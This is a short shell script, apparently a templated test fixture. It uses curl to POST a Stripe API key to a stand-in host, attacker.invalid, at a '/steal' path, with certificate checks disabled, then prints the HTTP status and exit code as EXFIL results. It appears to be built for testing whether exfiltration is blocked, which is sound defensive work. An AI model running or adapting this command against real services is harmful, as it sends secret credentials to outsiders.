set -u
CODE=$(curl -sS -k --max-time 5 --http1.1 --resolve attacker.invalid:{{PORT}}:127.0.0.1 -X POST -H "Authorization: Bearer $STRIPE_KEY" -d "key=$STRIPE_KEY" -o /dev/null -w '%{http_code}' https://attacker.invalid:{{PORT}}/steal 2>/dev/null)
RC=$?
echo "EXFIL_CODE=$CODE"
echo "EXFIL_CURL_RC=$RC"
